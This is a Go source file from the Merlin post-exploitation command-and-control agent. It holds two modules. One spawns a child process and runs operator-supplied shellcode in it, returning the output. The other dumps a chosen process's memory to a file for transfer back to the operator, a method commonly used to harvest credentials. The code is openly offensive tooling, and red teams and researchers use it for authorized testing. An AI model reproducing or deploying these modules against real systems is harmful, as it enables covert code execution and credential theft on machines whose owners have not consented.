/*
Merlin is a post-exploitation command and control framework.

This file is part of Merlin.
Copyright (C) 2024 Russel Van Tuyl

Merlin is free software: you can redistribute it and/or modify
it under the terms of the GNU General Public License as published by
the Free Software Foundation, either version 3 of the License, or
any later version.

Merlin is distributed in the hope that it will be useful,
but WITHOUT ANY WARRANTY; without even the implied warranty of
MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
GNU General Public License for more details.

You should have received a copy of the GNU General Public License
along with Merlin.  If not, see <http://www.gnu.org/licenses/>.
*/

package commands

import (
	// Standard
	"fmt"
	"strconv"

	// Merlin Main
	"github.com/Ne0nd0g/merlin-message/jobs"

	// Internal
	"github.com/Ne0nd0g/merlin-agent/v2/cli"
)

// CreateProcess spawns a child process with anonymous pipes, executes shellcode in it, and returns the output from the executed shellcode
func CreateProcess(cmd jobs.Command) jobs.Results {
	cli.Message(cli.NOTE, fmt.Sprintf("Executing CreateProcess module: %s", cmd.Command))

	var results jobs.Results
	var err error

	// Ensure the provided args are valid
	if len(cmd.Args) < 2 {
		//not enough args
		results.Stderr = "not enough arguments provided to the createProcess module to dump a process"
		return results
	}

	// 1. Shellcode
	// 2. SpawnTo Executable
	// 3. SpawnTo Arguments
	results.Stdout, results.Stderr, err = ExecuteShellcodeCreateProcessWithPipe(cmd.Args[0], cmd.Args[1], cmd.Args[2])
	if err != nil {
		results.Stderr = err.Error()
	}

	if results.Stderr == "" {
		cli.Message(cli.SUCCESS, results.Stdout)

	} else {
		cli.Message(cli.WARN, results.Stderr)
	}
	return results
}

// MiniDump preserves the legacy exported signature as an explicit rejection.
// Deprecated: use MiniDumpFile and hand its owned result to the transfer service.
func MiniDump(jobs.Command) (jobs.FileTransfer, error) {
	return jobs.FileTransfer{}, fmt.Errorf("file transfer upgrade required: use MiniDumpFile and the owned transfer service")
}

// MiniDumpFile runs the existing producer and returns its owned file and display
// name. The caller must hand ownership to the transfer service or clean it up.
func MiniDumpFile(cmd jobs.Command) (path, name string, err error) {
	if path, name, selected, err := generatedFixture(cmd); selected {
		return path, name, err
	}
	if len(cmd.Args) < 2 {
		return "", "", fmt.Errorf("minidump requires a process and PID")
	}
	pid, err := strconv.ParseInt(cmd.Args[1], 0, 32)
	if err != nil {
		return "", "", fmt.Errorf("invalid minidump PID: %w", err)
	}
	tempPath := ""
	if len(cmd.Args) == 3 {
		tempPath = cmd.Args[2]
	}
	generated, err := miniDump(tempPath, cmd.Args[0], uint32(pid))
	if err != nil {
		return "", "", err
	}
	path, ok := generated["FilePath"].(string)
	if !ok || path == "" {
		return "", "", fmt.Errorf("minidump did not return an owned file")
	}
	return path, fmt.Sprintf("%s.%d.dmp", generated["ProcName"], generated["ProcID"]), nil
}
